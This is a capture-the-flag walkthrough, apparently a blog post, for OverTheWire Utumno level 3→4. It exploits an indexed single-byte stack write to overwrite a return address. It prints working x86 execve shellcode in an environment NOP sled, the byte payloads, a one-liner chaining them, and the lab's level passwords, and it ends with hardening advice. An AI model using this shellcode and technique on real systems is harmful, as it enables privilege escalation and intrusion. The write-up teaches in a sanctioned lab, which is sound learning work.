---
title: "OverTheWire Utumno — Level 3 → 4"
description: "A step by step tutorial for OverTheWire Utumno Level 3 → 4."
pubDate: "2025-01-05"
slug: "overTheWire-Utumno-Level-3-to-4"
category: "Reverse Engineering"
series: "utumno"
seriesOrder: 4
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "memory-corruption", "got-overwrite", "gdb", "xor"]
officialUrl: "https://overthewire.org/wargames/utumno/utumno4.html"
comments: true
readingTime: 7
---

## Login

Use the password from **Level 2 → 3**:

```bash
ssh utumno3@utumno.labs.overthewire.org -p 2227
# password: zuudafiine
```

Then head to the game folder:

```bash
cd /utumno
```

---

## Task

Binary: **`/utumno/utumno3`**

* Your **stdin** controls where and what bytes get written on the stack.
* The program uses **two `getchar()` calls per loop iteration**:

  * The **first byte** influences the **target address offset** on the stack.
  * The **second byte** is the **data written** to that computed address.
* Goal: carefully craft 8 input bytes to **overwrite the saved return address** (one byte at a time), then return into a **NOP sled + shellcode** we stash in an environment variable.

---

## Under the Hood: Relative Stack Write & XOR Offset Math

Unlike a classic linear `strcpy` overflow, `/utumno/utumno3` does not smash contiguous bytes across a buffer boundary. Instead, it exposes an **unbounded indexed single-byte write** relative to `EBP`.

Walking through the compiler-generated x86 instructions in `main` reveals three details:

1. **Strength reduction for `3 * i`:** Instead of emitting an `imul` instruction, the compiler computes `3 * i` using two additions (`mov edx, eax`, `add eax, eax`, `add eax, edx`). That value then XORs the first `getchar()` byte (`xor ecx, eax`), obfuscating the index across loop iterations.
2. **Indexed byte write relative to `EBP`:** At `<+90>`, the second `getchar()` byte (`AL`) is written to `[ebp + ebx*1 - 0x24]`. Because `EBX` comes from a zero-extended byte (`movzx`), `EBX` can take any value in `0x00..0xff`, allowing writes across a 256-byte window from `EBP - 0x24` up to `EBP + 0xdb`.
3. **Why a byte-by-byte write matters:** On little-endian x86, the 4-byte saved return address lives at `[EBP + 4]` through `[EBP + 7]` (least-significant byte first). We only need four loop iterations—8 input bytes total—to rewrite `RET` cleanly without touching adjacent stack slots.

```text
  stdin pair (i = 0..3):  [ byte_0 (selector) ]  [ byte_1 (value) ]
                                  |                       |
                                  v                       |
                     EBX = byte_0 ^ (3 * i)               |
                                  |                       |
                                  v                       v
  Stack write:   *(uint8_t *)(EBP + EBX - 0x24)   =    byte_1

  High addresses
    [ EBP + 0x07 ]  saved RET MSB   <-- i=3: EBX = 0x2b (input: 0x2b ^ 9 = 0x22)
    [ EBP + 0x06 ]  saved RET       <-- i=2: EBX = 0x2a (input: 0x2a ^ 6 = 0x2c)
    [ EBP + 0x05 ]  saved RET       <-- i=1: EBX = 0x29 (input: 0x29 ^ 3 = 0x2a)
    [ EBP + 0x04 ]  saved RET LSB   <-- i=0: EBX = 0x28 (input: 0x28 ^ 0 = 0x28)
    [ EBP + 0x00 ]  saved EBP
    [ EBP - 0x24 ]  base of indexed write (EBX = 0)
    [ EBP - 0x3c ]  selector history buffer buf[i]
  Low addresses
```

Notice how clean the selector math becomes once written as an inverse XOR: since `(desired_EBX ^ (3 * i)) ^ (3 * i) == desired_EBX`, computing `first_byte = (0x24 + 4 + i) ^ (3 * i)` gives exact selector bytes `0x28, 0x2a, 0x2c, 0x22` for `i = 0, 1, 2, 3`.

---

## Source Code (Disassembly Excerpt)

As a quick static check before running `gdb`, `objdump -d -M intel /utumno/utumno3` lets you trace how `ECX` transfers into `EBX` between `<+59>` and `<+85>`, while `readelf -l /utumno/utumno3` confirms `GNU_STACK` is executable (`RWE`) and `checksec` shows no stack canary or PIE.

Core logic around the loop:

```
0x080483eb <+0>:   push ebp
0x080483ec <+1>:   mov  ebp,esp
...
0x08048401 <+22>:  mov  eax,[ebp-0xc]        ; EAX = first getchar() byte
0x08048404 <+25>:  mov  ecx,eax              ; ECX = first byte
0x08048406 <+27>:  lea  edx,[ebp-0x3c]
0x08048409 <+30>:  mov  eax,[ebp-0x8]        ; loop index i
0x0804840c <+33>:  add  eax,edx
0x0804840e <+35>:  mov  byte ptr [eax],cl    ; store first byte into buf[i]

0x08048418 <+45>:  movzx ecx,byte ptr [eax]  ; ECX = buf[i] (first byte)
0x0804841e <+51>:  mov  edx,eax              ; edx = i
0x08048422 <+55>:  add  eax,eax              ; eax = 2*i
0x08048424 <+57>:  add  eax,edx              ; eax = 3*i
0x08048426 <+59>:  xor  ecx,eax              ; ECX ^= 3*i

0x08048440 <+85>:  call getchar@plt          ; read second byte
0x08048445 <+90>:  mov  byte ptr [ebp+ebx*1-0x24],al ; write 2nd byte at EBP + EBX - 0x24

0x08048449 <+94>:  add  dword ptr [ebp-0x8],0x1 ; i++
0x0804844d <+98>:  call getchar@plt             ; read next first byte (or -1 to end)
```

**Takeaways:**

* Each iteration consumes **two input bytes**:

  1. the *selector* (becomes `EBX` after a small transform),
  2. the *payload* (written to `EBP + EBX - 0x24`).
* The transform is `EBX = (first_byte ^ (3*i))` at iteration **i = 0..3**.
* We’ll run **4 iterations** → **8 total input bytes** to patch each byte of the saved **RET**.

---

## Exploitation Steps

### 1) Find EBP & RET on entry

In `gdb` at `main`:

```
(gdb) x/8x $ebp
0xffffd688: 0x00000000 0xf7e2a286 0x00000001 0xffffd724 ...
              ^ EBP     ^ saved RET
```

So the **saved return address** lives at **`[EBP+4]`**; its last byte is at **`EBP+4`** (here `0xffffd68c`).

### 2) Derive the selector value for iteration 0

We want iteration **i=0** to hit `EBP+4` (RET’s LSB). At main+90, destination is:

```
dest = EBP + EBX - 0x24
```

For **i=0**, the transform is `EBX = first_byte ^ (3*0) = first_byte`.

Solve `EBP + EBX - 0x24 = EBP + 4` → `EBX = 0x28`.

**Check in gdb**:

```
(gdb) break *main+94
(gdb) run <<< $(python -c "print '\x28\x41'")
(gdb) x/8wx $ebp
0xffffd688: 0x00000000 0xf7e2a241 ...
```

We overwrote `RET`’s last byte with `0x41`. Success for the first pair.

### 3) Account for XOR(3\*i) on later iterations

Per iteration `i`, the “selector” becomes `EBX = first_byte ^ (3*i)`.
That means the required **input first byte** differs each round:

* i=0 → XOR 0
* i=1 → XOR 3
* i=2 → XOR 6
* i=3 → XOR 9

You repeat the address math for **`EBP+5`, `EBP+6`, `EBP+7`**, adjusting for the XOR.

### 4) Final 8-byte payload (from the run)

```
"\x28\x41\x2a\x42\x2c\x43\x22\x44"
```

Running with it:

```
$ gdb -q ./utumno3
(gdb) run <<< $(python -c "print '\x28\x41\x2a\x42\x2c\x43\x22\x44'")
Program received signal SIGSEGV, Segmentation fault.
0x44434241 in ?? ()
```

That shows control over RET (now `0x44434241`); next we’ll return into our shellcode.

### 5) Prepare env-based shellcode + sled

We’ll read the next password file by executing `/bin/cat /tmp/axc`, where `/tmp/axc` is a **symlink** to `/etc/utumno_pass/utumno4`.

```bash
export EGG=$(python - <<'PY'
print "\x90"*500 + (
  "\x31\xc0\x99\xb0\x0b"              # xor-eax/eax; cdq; mov al,0xb
  "\x52"                              # push edx
  "\x68\x2f\x63\x61\x74"              # push "//cat"
  "\x68\x2f\x62\x69\x6e"              # push "/bin"
  "\x89\xe3"                          # mov ebx,esp
  "\x52"                              # push edx
  "\x68\x2f\x61\x78\x63"              # push "/axc"
  "\x68\x2f\x74\x6d\x70"              # push "/tmp"
  "\x89\xe1"                          # mov ecx,esp
  "\x52"                              # push edx
  "\x89\xe2"                          # mov edx,esp
  "\x51\x53\x89\xe1"                  # push ecx; push ebx; mov ecx,esp
  "\xcd\x80"                          # int 0x80 (execve)
)
PY)
ln -s /etc/utumno_pass/utumno4 /tmp/axc
```

### 6) Find a return address into the sled

In one run, the sled appeared near **`0xffffdc9c`**:

```
(gdb) x/200x $esp
...
0xffffdc9c: 0x90909090 0x90909090 ...
```

So we’ll set RET to `0xffffdc9c` (little-endian bytes `\x9c\xdc\xff\xff`), byte-by-byte using the 8-byte input.

### 7) Win

```bash
python -c "print '\x28\x9c\x2a\xdc\x2c\xff\x22\xff'" | /utumno/utumno3
oogieleoga
```

The program prints the password (via our `cat` shellcode). 🎯

---

## Password

From my run:

```
oogieleoga
```

---

## Quick One-liner

```bash
export EGG=$(python - <<'PY'
print "\x90"*500 + "\x31\xc0\x99\xb0\x0b\x52\x68\x2f\x63\x61\x74\x68\x2f\x62\x69\x6e\x89\xe3\x52\x68\x2f\x61\x78\x63\x68\x2f\x74\x6d\x70\x89\xe1\x52\x89\xe2\x51\x53\x89\xe1\xcd\x80"
PY)
ln -sf /etc/utumno_pass/utumno4 /tmp/axc
python -c "print '\x28\x9c\x2a\xdc\x2c\xff\x22\xff'" | /utumno/utumno3
```

---

## Troubleshooting

* **Can’t hit the right byte?** Recompute the selector for each iteration using `first_byte = desired_EBX ^ (3*i)`, then ensure `EBP + EBX - 0x24` equals the exact target (`EBP+4+i`).
* **RET shows garbage / wrong endianness?** You’re writing bytes **LSB → MSB**. Confirm target addresses and write order in `gdb`.
* **No sled visible?** Increase NOP count in `EGG` and re-scan the stack (`x/1200x $esp-1200`).
* **Shellcode path mismatch?** Ensure the **symlink** `/tmp/axc` exists and points to `/etc/utumno_pass/utumno4`. Using a short 8-character path (`/tmp/axc`) avoids awkward padding or bad bytes inside the `execve` argument vector when `/bin/cat` runs under `utumno4` EUID.
* **Why `gdb` vs shell addresses drift:** Remember that `gdb` modifies environment variables and disables SUID privilege elevation via `ptrace`, so a 500-byte NOP sled in `EGG` gives plenty of margin when switching back to `/utumno/utumno3` directly.

---

## Hardening Note: Why Stack Canaries Miss This Bug

One subtle defensive takeaway from Utumno 3 is that **stack canaries (`-fstack-protector`) do not stop non-linear indexed writes**. A canary protects against contiguous overflows by placing a secret value between local buffers and saved `EBP`/`RET`. Because `[ebp + ebx - 0x24]` jumps directly to `EBP + 4..7` without overwriting `[ebp - 4]`, the canary stays untouched and passes its check right before `ret` transfers control to the corrupted address.

Eliminating this bug class requires defense in depth:

* **Explicit bounds validation:** Validate array indices against the exact allocated buffer size (`if (ebx >= BUF_LEN) abort();`) rather than trusting byte-sized user inputs as offsets.
* **W^X / NX enforcement:** Marking stack and environment pages non-executable (`NX`) prevents code parked in `EGG` from executing even if `RET` is hijacked.
* **ASLR + Shadow Stacks / CFI:** Address Space Layout Randomization prevents static `0xffffdc9c` targeting, while hardware Control-Flow Enforcement (Intel CET shadow stack) compares `RET` against a kernel-protected return stack before jumping.

---

**Congrats 🎉** You precisely **byte-patched RET via dual `getchar()` logic** and returned into an **env-based shellcode**—a beautiful demonstration of stack games and address math!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
